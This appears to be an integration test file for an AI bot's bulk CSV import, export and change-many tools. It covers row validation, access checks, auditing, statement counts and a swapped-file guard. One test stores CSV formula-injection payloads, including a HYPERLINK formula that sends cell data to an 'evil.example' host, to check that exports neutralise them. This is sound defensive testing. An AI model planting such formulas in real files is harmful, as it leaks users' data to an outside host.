import assert from "node:assert/strict";
import { mkdir, open, readFile, stat, writeFile } from "node:fs/promises";
import path from "node:path";
import test, { after, mock } from "node:test";
import { parse } from "csv-parse/sync";
import { appsHome, holdRegistryClock } from "../support/appsHome.mjs";
import { startBotRecords } from "../support/botRecords.mjs";
import { seedChat } from "../support/chatFixtures.mjs";
import { connectTestDatabase } from "../support/testDatabase.mjs";
import { cleanupStack } from "../support/cleanupStack.mjs";
import { addMember, ownerMember } from "../support/homeMembers.mjs";
import { tempFolder } from "../support/tempFolder.mjs";
import { queriesDuring } from "../support/queryCount.mjs";
import { buildAppTools } from "../../packages/bots/src/server/appTools.js";
import { botGateCtx, commandDataHandler, createBulkData } from "../../packages/bots/src/server/bulkData.js";

// A bot's bulk actions on a table (D-183): it exports records to a CSV in its files, imports a CSV's rows as new records
// and changes many records from a CSV with an id column, through the data gate as the bot: the person's access, every
// row checked before any is written, and each change audited.

// One home, its bot, its chat and its suppliers table for the file, made as it loads. The suppliers' steps (import,
// export, change many, the command's routes) are in order, each its own test going on from what the one before left;
// every other test (a filter refused, access, formulas, sizes and statement counts) makes its own table and runs alone. Each test stays far from JSKIT's 10 s a test: once a test passes its limit,
// its cleanup runs beside its work still going on, and a statement count of that work counts the cleanup's deletes
// too (one test of every step here reached 10.3 s on a loaded machine while counting a change of 1,100 records, and
// counted 11 more statements than for 600 where 9 are).
// The registry's cache clock held for the file's tests (node:test's own mock, reset with the file's cleanup), so a
// refresh of the home's tables never lands in one count and not another.
holdRegistryClock({ mock });
const cleanup = cleanupStack({ after });
cleanup.after(() => mock.reset());
const knex = await connectTestDatabase();
cleanup.after(() => knex.destroy());
const records = await startBotRecords(knex, cleanup);
const home = await appsHome(cleanup, { slug: "apps-bulk", knex, records });
const { apps, userId, workspaceId: homeId, workspace, options: call } = home;
await ownerMember(home);
const kid = await addMember(home, cleanup, "Kid");
const [bot] = await knex("bots").insert({ made_by: userId, workspace_id: homeId, name: "Tess", color: "#1E86FC" }).returning("id");
const botId = String(bot.id);
cleanup.after(() => knex("bots").where({ id: botId }).del());
const chat = await seedChat(knex, { homeId, people: [userId, kid], bots: [botId] });

// The bot's files: a folder of this file's own, read and written by path as the file store does.
const dir = await tempFolder(cleanup, "bulk-");
const real = (wanted) => path.join(dir, wanted.replace(/^\/files\//u, ""));
const saved = new Set();
const attempted = [];
const attemptedAll = attempted;
const turn = (person, { attempted = attemptedAll, fileAt = null } = {}) => buildAppTools({
  apps, directory: records.directory, call: person, botId, chatBotId: chat.chatBotIds.get(botId), userId, isBuilder: false,
  after: [], attempted, via: null, postLead: async () => {}, attempt: async () => ({}),
  // The person's rules let a change of many records through (D-311): these are the bulk actions' own steps.
  waitsForOk: async () => null,
  // As the file store answers one (files.store.existingFile): its real path, its folder and its stat.
  fileAt: fileAt ?? (async (wanted) => ({ real: real(wanted), folder: "chat", stat: await stat(real(wanted)) })),
  writeFile: async (wanted, text) => {
    await mkdir(path.dirname(real(wanted)), { recursive: true });
    await writeFile(real(wanted), text);
    saved.add(wanted);
  }
});
const run = (tool, input) => tool.execute(input, {});
await mkdir(real("/files/chat"), { recursive: true });
const put = (name, rows) => writeFile(real(`/files/chat/${name}`), rows.map((row) => row.join(",")).join("\n"));
const sheet = async (wanted) => parse(await readFile(real(wanted), "utf8"), { bom: true });
const owner = { type: "person", id: String(userId), name: "Pat" };
const { registry } = apps;
await registry.createTable(owner, { key: "suppliers", fields: [{ key: "name", type: "text", required: true }, { key: "status", type: "choice", choices: ["Active", "Paused"] }, { key: "spend", type: "money" }] }, call);
const tools = turn(call);
// A command's mercbot-data as the bot: it reads the bot's name at its first call, made here as the file loads, so the
// statements any test counts are its calls' own, whichever tests run.
const command = createBulkData({ apps, ctx: botGateCtx({ directory: records.directory, call, botId }).ctx, call });
await command.exportCsv({ table: "suppliers" });
const live = async () => (await apps.gate.read(home.ctx(owner), "suppliers", { page: { size: 200 } })).records;
/** The suppliers as they're kept, by field name and without their ids, by name. */
const suppliers = async () => {
  const table = (await registry.loadTables(call)).find((entry) => entry.key === "suppliers");
  const named = new Map(table.fields.map((field) => [field.id, field.key]));
  return (await live())
    .map(({ id: _id, ...record }) => Object.fromEntries(Object.entries(record).map(([key, value]) => [named.get(key) ?? key, value])))
    .sort((one, other) => one.name.localeCompare(other.name));
};
/**
 * A table of `count` people ("Person 0" on) made for one test, imported and exported by the bot's tools, and their
 * record ids in the order of their numbers: the tests of sizes and statements each have their own, so each runs alone.
 */
async function peopleTable(key, count) {
  await registry.createTable(owner, { key, fields: [{ key: "name", type: "text", required: true }] }, call);
  await put(`${key}.csv`, [["name"], ...Array.from({ length: count }, (_value, index) => [`Person ${index}`])]);
  const added = await run(tools.dataImport, { table: key, path: `/files/chat/${key}.csv` });
  assert.equal(added.imported, count, JSON.stringify(added));
  const exported = await run(tools.dataExport, { table: key, path: `/files/chat/${key}-ids.csv` });
  return (await sheet(exported.path)).slice(1).map(([id, name]) => [id, Number(name.split(" ")[1])])
    .sort((a, b) => a[1] - b[1]).map(([id]) => id);
}

/** A staff table of `count` people, each with an email no other may have, through the command; their ids in order. */
async function staffTable(key, count) {
  await registry.createTable(owner, { key, fields: [{ key: "name", type: "text", required: true }, { key: "email", type: "email", unique: true }] }, call);
  const added = await command.importCsv({ table: key, csv: ["name,email", ...Array.from({ length: count }, (_value, index) => `Staff ${index},old${index}@example.com`)].join("\n") });
  assert.equal(added.imported, count, JSON.stringify(added));
  return parse((await command.exportCsv({ table: key })).csv).slice(1).map(([id, name]) => [id, Number(name.split(" ")[1])])
    .sort((a, b) => a[1] - b[1]).map(([id]) => id);
}

test("an import checks every row first, and adds nothing when one fails", async () => {
  await put("bad.csv", [["Name", "status", "spend"], ["Acme", "Active", "1250.50"], ["", "Paused", "10"], ["Bolt", "Nope", "3"]]);
  const refused = await run(tools.dataImport, { table: "suppliers", path: "/files/chat/bad.csv" });
  assert.deepEqual(refused, {
    table: "suppliers",
    imported: 0,
    errors: [{ row: 3, message: "Name is required." }, { row: 4, message: "Status: must be one of: Active, Paused." }],
    ignored: [],
    calculated: []
  });
  assert.deepEqual(await suppliers(), []);
  assert.deepEqual(attempted, ["data_import"], "a refused import was still tried");
});

test("check_only checks a good file and adds nothing", async () => {
  await put("good.csv", [["Name", "status", "spend", "notes"], ["Acme", "Active", "1250.50", "x"], ["Bolt", "Paused", "10", ""], ["Cog", "Active", "", ""]]);
  const checked = await run(tools.dataImport, { table: "suppliers", path: "/files/chat/good.csv", check_only: true });
  assert.deepEqual([checked.checked, checked.errors, checked.ignored], [3, [], ["notes"]], JSON.stringify(checked));
  assert.deepEqual(await suppliers(), []);
  assert.deepEqual(attempted, ["data_import", "data_import"], "a check counts as tried");
});

test("an import adds every row of a good file, audited as the bot", async () => {
  const done = await run(tools.dataImport, { table: "suppliers", path: "/files/chat/good.csv" });
  assert.equal(done.imported, 3, JSON.stringify(done));
  assert.deepEqual(attempted, ["data_import", "data_import", "data_import"], "an import counts as a change for the reply's check");
  // Money in cents; an empty cell is no value.
  assert.deepEqual(await suppliers(), [
    { obsolete: false, name: "Acme", status: "Active", spend: 125050 },
    { obsolete: false, name: "Bolt", status: "Paused", spend: 1000 },
    { obsolete: false, name: "Cog", status: "Active", spend: null }
  ]);
  const audit = await knex("audit_events").where({ workspace_id: homeId, action: "create" }).orderBy("id").first();
  assert.deepEqual([audit.actor.type, audit.actor.name, audit.via.kind, audit.via.file], ["bot", "Tess", "import", "good.csv"]);
});

test("an export writes every record by field name, in a file shown under the reply", async () => {
  const exported = await run(tools.dataExport, { table: "suppliers", path: "/files/chat/out.csv" });
  assert.deepEqual([exported.status, exported.rows], ["exported", 3], JSON.stringify(exported));
  assert.ok(saved.has("/files/chat/out.csv"), "the file shows under the reply");
  const [header, ...rows] = await sheet("/files/chat/out.csv");
  assert.deepEqual(header, ["id", "name", "status", "spend"]);
  assert.deepEqual(rows.map((row) => row.slice(1)).sort(), [["Acme", "Active", "1250.5"], ["Bolt", "Paused", "10"], ["Cog", "Active", ""]]);
});

test("an export with a filter writes the records it matches", async () => {
  const filtered = await run(tools.dataExport, { table: "suppliers", where: 'status == "Active"', path: "/files/chat/active.csv" });
  assert.equal(filtered.rows, 2);
});

test("an export's filter on a field the table hasn't is refused, naming the fields it has", async () => {
  assert.deepEqual(await run(tools.dataExport, { table: "suppliers", where: 'stauts == "x"' }), { error: 'suppliers has no field "stauts" to filter on. Filter on one of name, status or spend.' });
});

test("change many reads an export's file back: an empty cell changes nothing, and obsolete yes puts a record away", async () => {
  const [, ...rows] = await sheet("/files/chat/out.csv");
  // Bolt becomes Active and keeps its spend (an empty cell changes nothing); Cog is marked obsolete.
  const byName = Object.fromEntries(rows.map((row) => [row[1], row[0]]));
  await put("change.csv", [["id", "status", "spend", "obsolete"], [byName.Bolt, "Active", "", ""], [byName.Cog, "", "", "yes"]]);
  const checked = await run(tools.dataChangeMany, { table: "suppliers", path: "/files/chat/change.csv", check_only: true });
  assert.deepEqual([checked.checked, checked.errors], [2, []], JSON.stringify(checked));
  const changed = await run(tools.dataChangeMany, { table: "suppliers", path: "/files/chat/change.csv" });
  assert.deepEqual(attempted.slice(3), ["data_change_many", "data_change_many"], "so does a change, and its check");
  assert.deepEqual([changed.changed, changed.obsolete, changed.errors], [1, 1, []], JSON.stringify(changed));
  const after = (await sheet((await run(tools.dataExport, { table: "suppliers", path: "/files/chat/after.csv" })).path)).slice(1);
  assert.deepEqual(after.map((row) => row.slice(1)).sort(), [["Acme", "Active", "1250.5"], ["Bolt", "Active", "10"]]);
});

test("change many changes nothing when a row fails, and names it", async () => {
  const [, ...rows] = await sheet("/files/chat/after.csv");
  await put("broken.csv", [["id", "status"], [rows[0][0], "Paused"], ["999999999", "Paused"], ["", "Paused"]]);
  const noId = await run(tools.dataChangeMany, { table: "suppliers", path: "/files/chat/broken.csv" });
  assert.deepEqual(noId.errors, [{ row: 4, message: "It has no id." }]);
  await put("broken.csv", [["id", "status"], [rows[0][0], "Paused"], ["999999999", "Paused"]]);
  const refused = await run(tools.dataChangeMany, { table: "suppliers", path: "/files/chat/broken.csv" });
  assert.deepEqual(refused, { table: "suppliers", changed: 0, obsolete: 0, errors: [{ row: 3, message: "That record doesn't exist." }], ignored: [], calculated: [] });
  assert.deepEqual(await suppliers(), [
    { obsolete: false, name: "Acme", status: "Active", spend: 125050 },
    { obsolete: false, name: "Bolt", status: "Active", spend: 1000 }
  ], "the first row's change was rolled back");
});

test("change many refuses a file without an id column, saying an export has one", async () => {
  assert.equal((await run(tools.dataChangeMany, { table: "suppliers", path: "/files/chat/good.csv" })).error, "The file needs an id column naming the record each row changes, as an export has.");
});

test("an import refuses a file with no rows under its header", async () => {
  await put("empty.csv", [["name"]]);
  assert.equal((await run(tools.dataImport, { table: "suppliers", path: "/files/chat/empty.csv" })).error, "The file has no rows under its header.");
});

test("a bot works with the person's access: a table they may only read is exported, never changed (D-138)", async () => {
  await registry.createTable(owner, { key: "family", fields: [{ key: "name", type: "text", required: true }] }, call);
  await registry.chooseAccess(owner, "family", { read: "everyone", change: "managers" }, call);
  await registry.createTable(owner, { key: "secrets", fields: [{ key: "name", type: "text", required: true }] }, call);
  await registry.chooseAccess(owner, "secrets", { read: "managers", change: "managers" }, call);
  const kids = turn(home.memberOptions(kid, workspace));
  await put("family.csv", [["name"], ["Pat"]]);
  assert.equal((await run(kids.dataExport, { table: "family", path: "/files/chat/family-out.csv" })).status, "exported");
  const imported = await run(kids.dataImport, { table: "family", path: "/files/chat/family.csv" });
  assert.equal(imported.error, "The person you work for may read family but not change it, so nothing was added or changed.", "no import into a table they only read");
  assert.equal((await run(kids.dataChangeMany, { table: "family", path: "/files/chat/family.csv" })).error, "The person you work for may read family but not change it, so nothing was added or changed.", "no changes either");
  assert.deepEqual(await run(kids.dataExport, { table: "secrets" }), { error: "Secrets is private: only owners and admins can see its records." }, "nor an export of a table they can't read");
});

// The rows a command writes add up across its requests up to 20,000: bulkDataLimits.test.js, at that real size.
test("a command's mercbot-data lists, exports and imports as the bot's tools do, and has no other routes", async () => {
  const handle = commandDataHandler(command);
  const listed = await handle({ method: "GET", path: "/tables" });
  assert.deepEqual(listed.json.tables.map((table) => table.table), ["suppliers", "family", "secrets"], JSON.stringify(listed));
  const exported = await handle({ method: "GET", path: "/tables/suppliers/export", query: { where: 'status == "Active"' } });
  assert.equal(exported.status, 200);
  assert.equal(parse(exported.text).length, 3, "a header and the two Active suppliers");
  const body = "name,status\nDent,Active\n";
  assert.deepEqual((await handle({ method: "POST", path: "/tables/suppliers/import", query: { check: "1" }, body })).json.checked, 1);
  assert.equal((await handle({ method: "POST", path: "/tables/suppliers/import", query: { file: "dent.csv" }, body })).json.imported, 1);
  const audit = await knex("audit_events").where({ workspace_id: homeId, action: "create" }).orderBy("id", "desc").first();
  assert.deepEqual([audit.actor.name, audit.via.file], ["Tess", "dent.csv"]);
  assert.equal((await handle({ method: "DELETE", path: "/tables/suppliers" })).status, 404);
  assert.equal((await handle({ method: "GET", path: "/tables/nope/export" })).status, 404);
});

test("an export writes text a spreadsheet would run as a formula after a quote, and an import reads it back without", async () => {
  await registry.createTable(owner, { key: "remarks", fields: [{ key: "text", type: "text", required: true }] }, call);
  // (A record's text never starts with a tab or a carriage return: the gate trims them.)
  const risky = ["=HYPERLINK(\"https://evil.example/?\"&A1,\"Open\")", "+1+2", "-3", "@SUM(A1)", "plain", "'quoted"];
  for (const text of risky) await apps.gate.create(home.ctx(owner), "remarks", { text });
  const exported = await run(tools.dataExport, { table: "remarks", path: "/files/chat/remarks.csv" });
  assert.equal(exported.rows, risky.length);
  const cells = (await sheet("/files/chat/remarks.csv")).slice(1).map(([, text]) => text);
  assert.deepEqual(cells.sort(), [
    "'+1+2", "'-3", "'=HYPERLINK(\"https://evil.example/?\"&A1,\"Open\")", "'@SUM(A1)", "'quoted", "plain"
  ].sort());
  // The same file imported again holds the very same texts.
  const imported = await run(tools.dataImport, { table: "remarks", path: "/files/chat/remarks.csv" });
  assert.equal(imported.imported, risky.length, JSON.stringify(imported));
  const texts = (await apps.gate.read(home.ctx(owner), "remarks", { page: { size: 50 } })).records.map((record) => Object.values(record).find((value) => typeof value === "string" && risky.includes(value)));
  assert.deepEqual(texts.sort(), [...risky, ...risky].sort());
});

test("a file of 1,200 rows goes in at once", async () => {
  await registry.createTable(owner, { key: "contacts", fields: [{ key: "name", type: "text", required: true }] }, call);
  await put("many.csv", [["name"], ...Array.from({ length: 1200 }, (_value, index) => [`Person ${index}`])]);
  assert.equal((await run(tools.dataImport, { table: "contacts", path: "/files/chat/many.csv" })).imported, 1200);
});

test("an export's statements follow its pages, not its rows", async () => {
  for (const [key, count] of [["few", 100], ["pair", 200], ["pages", 1200]]) await peopleTable(key, count);
  // Pages of 200, read until one comes short: 100 records take one read, 200 two (the second empty), 1,200 seven. Each
  // read past the first costs what the second did, however many records the table holds.
  const small = await queriesDuring(knex, () => run(tools.dataExport, { table: "few", path: "/files/chat/few-out.csv" }));
  const two = await queriesDuring(knex, () => run(tools.dataExport, { table: "pair", path: "/files/chat/pair-out.csv" }));
  let big = null;
  const many = await queriesDuring(knex, async () => (big = await run(tools.dataExport, { table: "pages", path: "/files/chat/pages-out.csv" })));
  assert.equal(big.rows, 1200);
  assert.equal(many - small, 6 * (two - small), `${many} statements for 1,200 records, ${two} for 200, ${small} for 100`);
});

test("change many sends the same statements for 1 changed row as for 100, in a table of 1,200", async () => {
  // A change reads the records it names, their links and checks once, and writes them together: the same statements
  // for 1 changed row as for 100, whatever the table holds (1,200 here).
  const ids = await peopleTable("renamed", 1200);
  const changeOf = async (count, name) => {
    await put(name, [["id", "name"], ...ids.slice(0, count).map((id, index) => [id, `Changed ${name} ${index}`])]);
    let result = null;
    const statements = await queriesDuring(knex, async () => (result = await run(tools.dataChangeMany, { table: "renamed", path: `/files/chat/${name}` })));
    assert.equal(result.changed, count, JSON.stringify(result));
    return statements;
  };
  const one = await changeOf(1, "one.csv");
  const ten = await changeOf(10, "ten.csv");
  const hundred = await changeOf(100, "hundred.csv");
  assert.deepEqual([ten, hundred], [one, one], `${hundred} statements for 100 changed rows, ${ten} for 10, ${one} for 1`);
});

test("a file past 500 rows goes in whole: a row refused as it's written, past the first 1,000, leaves none of the file", async () => {
  await registry.createTable(owner, { key: "members", fields: [{ key: "name", type: "text", required: true }, { key: "email", type: "email", unique: true }] }, call);
  const members = async () => (await apps.gate.read(home.ctx(owner), "members", { page: { size: 1 } })).total;
  // Someone takes row 1,151's email just as the file is written (after any check before it), as the help page says can
  // happen: the gate's own unique check refuses that row.
  let taken = false;
  const gate = Object.freeze({
    ...apps.gate,
    async importRecords(ctx, table, rows, importOptions = {}) {
      if (!importOptions.dryRun && !taken) {
        taken = true;
        await apps.gate.create(home.ctx(owner), "members", { name: "Quick", email: "member1150@example.com" });
      }
      return apps.gate.importRecords(ctx, table, rows, importOptions);
    }
  });
  const bulk = createBulkData({ apps: { ...apps, gate }, ctx: botGateCtx({ directory: records.directory, call, botId }).ctx, call });
  const csv = (size) => ["name,email", ...Array.from({ length: size }, (_value, index) => `Member ${index},member${index}@example.com`)].join("\n");
  const refused = await bulk.importCsv({ table: "members", csv: csv(1200), file: "members.csv" });
  assert.deepEqual([refused.imported, refused.errors], [0, [{ row: 1152, message: "Email: another record already has that, and each record's must be different." }]], JSON.stringify(refused));
  assert.equal(await members(), 1, "only the record added meanwhile");
});

test("an import of 1,100 rows costs 3 statements more than one of 600: a file is one call to the gate", async () => {
  // 1,100 rows cost 3 statements more than 600, the records' insert and id update and their audit entries' insert for
  // the further 500 (appsImport.integration.test.js).
  const statements = async (size, key) => {
    await registry.createTable(owner, { key, fields: [{ key: "name", type: "text", required: true }] }, call);
    let result = null;
    const count = await queriesDuring(knex, async () => (result = await command.importCsv({ table: key, csv: ["name", ...Array.from({ length: size }, (_value, index) => `Person ${index}`)].join("\n"), file: `${key}.csv` })));
    assert.equal(result.imported, size, JSON.stringify(result));
    return count;
  };
  const twoChunks = await statements(600, "six_hundred");
  const threeChunks = await statements(1100, "eleven_hundred");
  assert.equal(threeChunks - twoChunks, 3, `1,100 rows took ${threeChunks} statements, 600 took ${twoChunks}`);
});

test("a change of more than 500 rows goes in whole: a row refused as it's written, past the first 1,000, changes no record", async () => {
  const csv = (header, lines) => [header, ...lines].join("\n");
  const staffIds = await staffTable("staff", 1200);
  // Someone takes row 1,151's new email just as the file is written (after any check before it).
  let taken = false;
  const gate = Object.freeze({
    ...apps.gate,
    async changeRecords(ctx, table, rows, changeOptions = {}) {
      if (!changeOptions.dryRun && !taken) {
        taken = true;
        await apps.gate.create(home.ctx(owner), "staff", { name: "Quick", email: "new1150@example.com" });
      }
      return apps.gate.changeRecords(ctx, table, rows, changeOptions);
    }
  });
  const bulk = createBulkData({ apps: { ...apps, gate }, ctx: botGateCtx({ directory: records.directory, call, botId }).ctx, call });
  const refused = await bulk.changeCsv({ table: "staff", csv: csv("id,email", staffIds.map((id, index) => `${id},new${index}@example.com`)), file: "staff.csv" });
  assert.deepEqual([refused.changed, refused.obsolete, refused.errors], [0, 0, [{ row: 1152, message: "Email: another record already has that, and each record's must be different." }]], JSON.stringify(refused));
  const emails = parse((await command.exportCsv({ table: "staff" })).csv).slice(1).map((row) => row[2]);
  assert.deepEqual([emails.length, emails.filter((email) => email.startsWith("old")).length], [1201, 1200], "every record as it was, and the one added meanwhile");
});

test("a change of 1,100 records costs 9 statements more than one of 600, in pages of the rows", async () => {
  // A file is one call to the gate: changing 1,100 records costs 9 statements more than 600, all in pages of the rows:
  // 3 more reads of the records by id and 3 more of their unique values (200 at a time), one more of AnyAPI's check of
  // the ids (1,000 at a time), and one more update and one more insert of audit entries (500 at a time).
  const ids = await staffTable("crew", 1200);
  const changing = async (size, round) => {
    let result = null;
    const lines = ids.slice(0, size).map((id, index) => `${id},Staff ${index} ${round}`);
    const count = await queriesDuring(knex, async () => (result = await command.changeCsv({ table: "crew", csv: ["id,name", ...lines].join("\n"), file: `${round}.csv` })));
    assert.deepEqual([result.changed, result.errors], [size, []], JSON.stringify(result));
    return count;
  };
  const twoChunks = await changing(600, "first");
  const threeChunks = await changing(1100, "second");
  assert.equal(threeChunks - twoChunks, 9, `1,100 changes took ${threeChunks} statements, 600 took ${twoChunks}`);
});

// A bot's command can swap a folder on the way for a link between the file's check and its read: an import reads the
// file opened and checked (files.store.openFile's handle), never its path again, which here leads to another file.
test("an import reads the file it opened, never its path again", async () => {
  await put("opened.csv", [["name", "status"], ["Opened Co", "Active"]]);
  await put("swapped-in.csv", [["name", "status"], ["Outside Co", "Active"], ["Outside Two", "Paused"]]);
  const handle = await open(real("/files/chat/opened.csv"));
  const opened = turn(call, {
    attempted: [],
    fileAt: async () => ({ real: real("/files/chat/swapped-in.csv"), folder: "chat", stat: await handle.stat(), handle })
  });
  const checked = await run(opened.dataImport, { table: "suppliers", path: "/files/chat/opened.csv", check_only: true });
  assert.deepEqual([checked.checked, checked.errors], [1, []], JSON.stringify(checked));
  await assert.rejects(handle.stat(), { code: "EBADF" }, "the file opened is closed once read");
});
